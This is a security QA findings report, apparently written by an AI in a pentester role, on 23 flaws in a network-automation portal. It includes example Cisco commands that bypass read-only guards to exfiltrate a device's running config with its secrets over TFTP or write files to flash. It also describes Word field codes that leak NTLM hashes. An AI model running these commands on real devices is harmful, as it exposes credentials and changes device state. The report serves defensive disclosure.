# Claude findings: sections F (API) and H (security)

Found by Claude (security pentester role) on 2026-12-31 in `qa/full-campaign-claude`. Severities
follow `docs/qa/QA_AUDIT.md` section C. CVSS 4.0 vectors are my own base-metric judgement; I did
not run them through the FIRST calculator, so the scores are approximate. No lab address,
hostname or credential appears here. Results table: `claude-results-FH.md`.

| ID | Severity | Title |
|---|---|---|
| QA-H-1 | S1 | Abbreviated pipe keywords (`| redir`, `| t`, `| app`) bypass every read-only guard |
| QA-H-2 | S2 | ASA `show tech-support file disk0:/…` writes a file and passes the guard |
| QA-H-3 | S2 | Attachment download returns HTTP 500 for non-Latin-1 file names |
| QA-H-4 | S2 | FCR number set to the API's temp file name when the Word file has none |
| QA-H-5 | S3 | .docx with OLE embeddings, ActiveX or external field codes is accepted |
| QA-H-6 | S2 | The route-policy guard test only sees `/api/v1/me` and checks nothing else |
| QA-H-7 | S2 | Live portal down for 7 days while Docker reports Caddy healthy |
| QA-H-8 | S3 | No container drops capabilities, uses no-new-privileges or a read-only root |
| QA-H-9 | S3 | Valkey runs as root with its password on the command line |
| QA-H-10 | S3 | OpenBao listens without TLS and has its UI on |
| QA-H-11 | S3 | Upload form text fields have no length limits |
| QA-H-12 | S3 | OPA policies are never queried; roles live only in Python |
| QA-H-13 | S3 | Portal CSP allows `style-src 'unsafe-inline'` |
| QA-H-14 | S4 | Caddy error responses drop the security headers |
| QA-H-15 | S4 | `/backups/{job_ref}` returns 500 for Unicode digits or very long numbers |
| QA-H-16 | S4 | Alloy redaction garbles log lines (`${1}[REDACTED]${1}…`) |
| QA-H-17 | S4 | SSE streams outlive token expiry and sign-out by up to 30 min |
| QA-H-18 | S4 | Signed-in multipart errors logged as "unauthenticated" and not audited |
| QA-H-19 | S4 | Refresh-token rotation off for the public portal client |
| QA-H-20 | S3 | FCR service parser silently drops text; `tcp/-1` becomes port 1 |
| QA-H-21 | S4 | Running Caddy and Postgres images no longer exist by ID |
| QA-H-22 | S4 | `/ready` reports Keycloak down on the first call after idle |
| QA-H-23 | S4 | `requester` filter passes `%` and `_` into `LIKE` unescaped |

Counts: S1 = 1, S2 = 5, S3 = 8, S4 = 9 (total 23).

---

## QA-H-1 (S1): abbreviated pipe keywords bypass every read-only guard

**Where:** `gai/drivers/readonly.py:33-36` (`_FORBIDDEN_PIPE_RE`),
`gai/configstore/allowlist.py:12` (`_PIPE_WRITE_RE`), `gai/asa/session.py:19` (`_REDIRECT_RE`),
and the database function `gai.show_command_allowed` (`db/migrations/versions/0013_device_config_management.py:97`).

**What:** each layer refuses a pipe target only when it is the full word
(`\|\s*(redirect|tee|append|save|email)\b`). Cisco CLIs accept any unambiguous abbreviation of a
keyword. Everyday use relies on that after the pipe (`| i`, `| b`, `| sec`), and the same rule
covers `| redir`, `| red`, `| t`, `| te` and `| app`. So these pass all four layers:

```
show running-config | red tftp://192.0.2.1/qa.txt   # sends the full config off the device
show running-config | redir flash:qa.txt            # writes a file on the device
show running-config | t bootflash:qa.txt            # tee, NX-OS / IOS
show running-config | app disk0:/qa.txt             # ASA append
```

**Impact:** a command set (role `show_set.manage`: senior, principal, HOD), or a `--command`
passed to a `*-show-commands-run.py` script, can write files to firewall, switch or router flash.
It can also send the running config, with its secrets, to any TFTP, FTP or SCP server the device
can reach. Any engineer with `device.show` can then run that set on every device. This breaks the
core read-only promise, and QA_AUDIT C names "a path that bypasses the read-only guard" as its
S1 example. CVSS 4.0 (approx.): `AV:N/AC:L/AT:N/PR:H/UI:N/VC:H/VI:L/VA:N/SC:H/SI:L/SA:N`, high.

**Reproduction (offline, no device):**
`pytest -q tests/api/test_qa_security_readonly.py` gives 23 xfails for this finding.
Live DB check, read-only: `SELECT gai.show_command_allowed('ios','show running-config | redir flash:qa.txt')`
→ `t`; the same with full `redirect` → `f`.

**Not verified:** I did not run these on the lab devices (the brief says not to touch them, and
SSH is blocked in this session). Sources: Cisco IOS Configuration Fundamentals command reference,
`show … | redirect / tee / append` (https://cisco.com/en/US/docs/ios/fundamentals/command/reference/cf_s1.html);
Cisco "Using Cisco IOS Software", abbreviating commands
(https://www.cisco.com/en/US/docs/ios/preface/usingios_ps2209_TSD_Products_Configuration_Guide_Chapter.html),
both looked up 2026-12-31. Before closing this finding, a lab engineer should confirm on the lab
IOS and ASA, under the lab lock, with a harmless file name, and then delete the file.

**Fix:** replace the deny-list with an allow-list for each segment after `|`. The first word must
be a prefix of an allowed filter (`include`, `exclude`, `begin`, `section`, `count`, `grep`,
`egrep`, `last`, `no-more`, `json`, `xml`, by platform). It must also not be a prefix of any
writer (`redirect`, `tee`, `append`, `save`, `email`, `gzip`, …). Also refuse any
filesystem or URL token (`flash:`, `bootflash:`, `disk0:`, `nvram:`, `tftp://`, `ftp://`,
`scp://`, `http(s)://`, `usb…:`) outside the exact `more system:running-config`. Change all four
layers together, the DB function in a **new** migration, and add the cases to
`tests/fixtures/show_command_vectors.json` so the parity test keeps the layers in step.

## QA-H-2 (S2): ASA `show tech-support file` writes a file on the firewall

**Where:** `gai/drivers/asa.py:415-428` (`check_asa_command`), `gai/drivers/readonly.py:43`.

**What:** `show tech-support file disk0:/qa.txt` starts with `show `, has no pipe and no
forbidden word, so both ASA layers accept it. On ASA the `file` keyword writes the output to flash
(not verified on the lab ASA).

**Impact:** writes files to a firewall's disk (state change; can fill flash). CVSS 4.0 (approx.):
`AV:N/AC:L/AT:N/PR:H/UI:N/VC:N/VI:L/VA:L/SC:N/SI:L/SA:L`, medium.

**Reproduction:** `tests/api/test_qa_security_readonly.py::test_asa_guard_refuses_show_tech_support_file_destination` (xfail).

**Fix:** the filesystem-token rule from QA-H-1 covers it. Also refuse the `file` keyword after
`show tech-support` on ASA and FTD.

## QA-H-3 (S2): attachment download fails with HTTP 500 for non-Latin-1 names

**Where:** `gai/api/routes/_download.py:164` (`final_name`) and `:179` (`StreamingResponse`).

**What:** the raw uploaded name goes into `Content-Disposition: attachment; filename="…"`.
Starlette encodes headers as Latin-1, so an Arabic or Urdu name (common for this user base)
raises `UnicodeEncodeError` and returns 500. The `file.downloaded` audit row is written
first, so the audit says the file was downloaded when it wasn't. Backslashes are not escaped
either (`filename="a\b.docx"` reads as `ab.docx`).

**Reproduction:** `tests/api/test_qa_security_downloads_uploads.py::test_attachment_download_with_non_ascii_filename_succeeds` (xfail).

**Fix:** send `filename="<ASCII fallback from safe_download_label>"; filename*=UTF-8''<percent-encoded name>`
(RFC 6266 / RFC 5987). Strip CR, LF, `\` and `"`. Write the audit row only after the headers are
built.

## QA-H-4 (S2): FCR number becomes `gai-intake-<random>` when the Word file has none

**Where:** `gai/fcr/word.py:316` (falls back to `Path(path).stem`), used by
`gai/api/routes/actions.py:360` and `:410` (fallback order `form → doc_fcr_num → gnoc_cr_number`).

**What:** the API writes the upload to `tempfile.mkstemp(prefix="gai-intake-")` and parses it. With
no FCR number in the document, `read_word_fcr` uses the temp file stem, so the FCR is stored as
`gai-intake-6sbz4yb7` and never falls back to the GNOC CR number. Preview shows `gai-preview-…`.

**Reproduction:** `test_upload_without_fcr_number_falls_back_to_gnoc_cr` and
`test_preview_without_fcr_number_does_not_leak_temp_name` (both xfail).

**Fix:** pass the original upload name to `read_word_fcr` (or a flag that turns the stem fallback
off) and treat an FCR id taken from a stem as "none", so the GNOC CR fallback applies.

## QA-H-5 (S3): .docx with embedded active content is accepted

**Where:** `gai/fcr/upload_check.py:38` (`_MACRO_NAME_PARTS`), `validate_docx_bytes`.

**What:** only `vbaProject.bin`, `vbaData.xml` and `/macros/` are refused. These are accepted,
stored and later served to reviewers: OLE embeddings (`word/embeddings/*.bin`, which can hold
packaged executables), ActiveX (`word/activeX/`), a renamed macro part, and field codes such as
`INCLUDEPICTURE "http://203.0.113.5/x.png"` or `\\host\share`. Those field codes make Word reach
out (NTLM hash leak) when a reviewer opens the file.

**Fix:** refuse `word/embeddings/`, `word/activeX/`, any part whose content type in
`[Content_Types].xml` is macro-enabled, or OLE/ActiveX, and `INCLUDEPICTURE`, `INCLUDETEXT`,
`LINK`, `DDE` and `DDEAUTO` field codes in `document.xml`, headers and footers. Test:
`test_preview_refuses_embedded_active_content` (xfail).

## QA-H-6 (S2): the route-policy guard test is vacuous on FastAPI 0.165

**Where:** `tests/api/test_rbac.py:78-96`.

**What:** the test iterates `api_app.routes` and keeps only `APIRoute`. On the pinned FastAPI 0.165
every `include_router` is an `_IncludedRouter`, so the only route checked is `/api/v1/me`, which
is on the exception list. A new route without `require(...)` on any router passes. QA_AUDIT B9
requires that "a new route without an entry in that table fails the guard test".

**Reproduction:** `tests/api/test_qa_security_rbac_guard.py::test_existing_guard_detects_an_unguarded_included_route`
(xfail). The same file's `test_every_included_route_declares_a_permission` walks all 58 routes
correctly and passes today.

**Fix:** walk `_IncludedRouter.original_router` recursively (as `gai/api/metrics.py:61`
already does) and check sub-dependencies too (`_declared_permissions`). This makes a test stronger,
which `tests/guards` rules allow.

## QA-H-7 (S2): live portal unreachable for a week while Docker says healthy

**Where:** running stack; `deploy/compose/docker-compose.yml` (Caddy healthcheck); Caddy bind
address in the stack environment.

**What:** `gai-caddy-1` has no network attachment (`NetworkSettings.Networks = {}`, it can't resolve
`api`), and its 80/443 bindings point at an address this VM no longer holds (connection refused).
Prometheus `GaiServiceDown{instance="https://caddy:443/"}` has been firing since
2026-12-24T12:00Z. The Docker healthcheck only probes Caddy's admin API
(`wget http://127.0.0.1:2019/config/`), so the container shows `Up 8 days (healthy)`.

**Impact:** nobody can reach the portal, API or Keycloak through the front door, and the
container health misleads `gaictl doctor` and operators.

**Fix:** a healthcheck that proves the site works (for example `wget --no-check-certificate`
to `https://127.0.0.1/` with the portal SNI, or Caddy's reverse-proxy health). `gaictl doctor`
should compare the bind address with the host's addresses. Operator action (not done by me):
re-render the bind address and recreate Caddy through `gaictl`.

## QA-H-8 (S3): no container hardening

**Where:** `deploy/compose/docker-compose.yml` (no `cap_drop`, `security_opt`, `read_only` anywhere).

**What:** all 20 containers: `CapDrop=[]`, `SecurityOpt=[]`, `ReadonlyRootfs=false`. These run as
root: Caddy (default capability set `CapEff 00000000a80425fb`, including `NET_RAW`), Valkey,
Alloy, Batfish, NetBox, NetBox worker, blackbox-exporter.

**Fix:** set `security_opt: ["no-new-privileges:true"]` and `cap_drop: [ALL]` by default. Add back
only `NET_BIND_SERVICE` for Caddy, or run it as non-root on high ports. Use `read_only: true` with
`tmpfs: /tmp` for api, worker, recorder, opa, alloy, prometheus and blackbox. Add a guard test
that renders the compose file and checks these keys.

## QA-H-9 (S3): Valkey runs as root and exposes its password on the command line

**Where:** `deploy/compose/docker-compose.yml:85`
(`command: ["sh", "-c", "exec valkey-server … --requirepass \"$$VALKEY_PASSWORD\""]`).

**What:** the image's entrypoint drops to the `valkey` user only when the first argument is
`valkey-server`. Starting with `sh -c` skips that, so `valkey-server` runs as uid 0. The
expanded password sits in `/proc/<pid>/cmdline` for any process in the container. The DSN with
the `gai_api` password and the Valkey password are also plain environment variables on api and
worker, readable through `docker inspect` by anyone in the `docker` group.

**Fix:** `command: ["valkey-server", "/run/valkey.conf"]` with `requirepass` in a mounted 0400
file (or an ACL file). Give api and worker their secrets through `*_FILE` paths rather than
environment variables.

## QA-H-10 (S3): OpenBao without TLS, UI enabled

**Where:** `deploy/openbao/openbao.hcl:10` (`tls_disable = 1`), `:17` (`ui = true`).

**What:** worker and API tokens and every secret read cross the `gai_core` bridge in plain HTTP,
and the UI is served on `127.0.0.1:8200`. Every other container on `gai_core` (14 of them,
including Caddy, Grafana, Prometheus, Keycloak and Batfish) can reach it in plain HTTP.

**Fix:** a TLS listener with a cert from the install CA, `ui = false` (or bound to loopback
inside the container only), and clients that pin that CA.

## QA-H-11 (S3): upload form fields have no length limits

**Where:** `gai/api/routes/actions.py:286-301` (`Form(...)` without `max_length`), `gai/fcr/intake.py:77-104`.

**What:** a 100 000-character `gnoc_cr_number` is accepted (202) and stored. Each of the 12 text
parts can be up to 1 MB (python-multipart default). `approval_emails` has no count limit.

**Fix:** `Form(..., max_length=…)` for each field (for example 64 for numbers, 255 for subject and
owner, 4 000 for reason and notes), matching `Field(max_length=…)` on `FcrIntake`, and a cap of
10 approval emails.

## QA-H-12 (S3): OPA policies are not used by the API

**Where:** `deploy/opa/gai/approval.rego`, `deploy/opa/gai/integrations.rego`; `gai/api/rbac.py`.

**What:** no code in `gai/` or `scripts/` queries OPA. All role checks are
`ROLE_PERMISSIONS` in Python. The rego files are a second, unused source of truth that can drift
(the plan's F01 says "wrong role → 403 (OPA)").

**Fix:** either call OPA from the API for the decisions it owns, or remove the policies and the
container. In both cases add a parity test (rego `opa test` vectors equal to the Python table).

## QA-H-13 (S3): portal CSP keeps `style-src 'unsafe-inline'`

**Where:** `deploy/caddy/Caddyfile:24`. QA_AUDIT B9 asks for a CSP without `unsafe-inline`.

**Fix:** build the portal with extracted CSS (no runtime style injection) or use a nonce or hash,
then drop `'unsafe-inline'`.

## QA-H-14 (S4): Caddy error responses lose the security headers

**Where:** `deploy/caddy/Caddyfile` (`gai_common_headers`, `header` blocks).

**What:** a 502 from `reverse_proxy` comes back with only `Cache-Control`, CSP and XFO. HSTS,
nosniff, Referrer-Policy and Permissions-Policy are missing, and `Server: Caddy` is present (the
`-Server` deletion isn't applied).

**Fix:** use `header { defer … }` in the snippet, or add a `handle_errors` block that imports the
headers.

## QA-H-15 (S4): `/backups/{job_ref}` returns 500 on odd digits

**Where:** `gai/api/read_store.py:3349` and `:4031` (`if clean.isdigit(): int(clean)`).

**What:** `'²'.isdigit()` is True but `int('²')` raises `ValueError`, giving 500. A 30-digit string
overflows `bigint` in Postgres, also 500.

**Fix:** `clean.isascii() and clean.isdigit() and len(clean) <= 18`; anything else goes to the
UUID branch or 404.

## QA-H-16 (S4): Alloy redaction garbles lines

**Where:** `deploy/alloy/config.alloy:47-63`.

**What:** Alloy's `stage.replace` replaces **each capture group** with the template, and `${1}` is
not expanded. So `password=x` becomes `${1}[REDACTED]${1}[REDACTED]${1}[REDACTED]`. The secret is
removed (no leak), but the key name is lost, which makes the logs hard to read. Seen in Loki on
2026-12-31.

**Fix:** use non-capturing groups for the prefix, a single capture for the value, and
`replace = "[REDACTED]"`.

## QA-H-17 (S4): SSE outlives the token

**Where:** `gai/api/config.py:69` (`sse_max_duration_seconds = 1800`), `gai/api/routes/runs.py:63`.

**What:** the token is checked once at connect (lifetime 300 s). The stream then runs up to
30 min, so a user who signs out or is disabled keeps receiving run output.

**Fix:** end the stream at the token's `exp` (the client reconnects with a fresh token and
`Last-Event-ID`).

## QA-H-18 (S4): signed-in multipart errors logged as unauthenticated

**Where:** `gai/api/audit.py:110`.

**What:** when form parsing fails (400 `Part exceeded maximum size`) before dependencies run, no
principal is set. The line says "Rejected unauthenticated POST …" and no audit row is written.

**Fix:** word the log as "rejected before authentication", and audit 4xx on mutating routes once a
token was present.

## QA-H-19 (S4): refresh-token rotation off for the public SPA client

**Where:** `deploy/keycloak/gai-realm.json` (realm `revokeRefreshToken` unset; client `gai-portal` at line 92).

**Fix:** `"revokeRefreshToken": true, "refreshTokenMaxReuse": 0` (OAuth 2.0 for browser-based apps
BCP: rotate refresh tokens for public clients).

## QA-H-20 (S3): FCR service parser silently changes the request

**Where:** `gai/fcr/intent.py:212` (`parse_service`).

**What:** not an injection (the output is always clean tokens), but text is silently reinterpreted.
`tcp 443 | redir disk0:/x` gives `tcp/443` with no warning, `tcp/www;wr` gives `tcp/80`, and
`tcp/-1` gives **port 1**, a wrong rule with no issue raised.

**Fix:** raise an `error` issue for leftover text and for negative or empty range bounds.

## QA-H-21 (S4): running images can't be traced

**What:** `docker image inspect` of the image IDs used by `gai-caddy-1` and `gai-postgres-1` →
`No such image`. The images were removed or re-tagged after the containers started, so B03
("versions match `deploy/versions.env`") can't be proved for them.

**Fix:** `gaictl doctor` should report container image digest against the pinned digest, and the
upgrade should not prune images still in use.

## QA-H-22 (S4): flaky readiness

**What:** the first `/api/v1/ready` after idle returned 503 `keycloak: fail`; the next call and an
in-container `check_reachable(2.0)` returned OK. The readiness timeout is 1 s
(`readiness_timeout_seconds`) on a reused keep-alive connection.

**Fix:** retry once on a connection error, or use a fresh connection for the probe.

## QA-H-23 (S4): LIKE wildcards not escaped

**Where:** `gai/api/read_store.py:1442` (`lower(coalesce(f.requester,'')) LIKE %s`).

**What:** parameterised (no SQL injection), but `%` and `_` from the user act as wildcards.

**Fix:** escape `\`, `%`, `_` and add `ESCAPE '\'`.
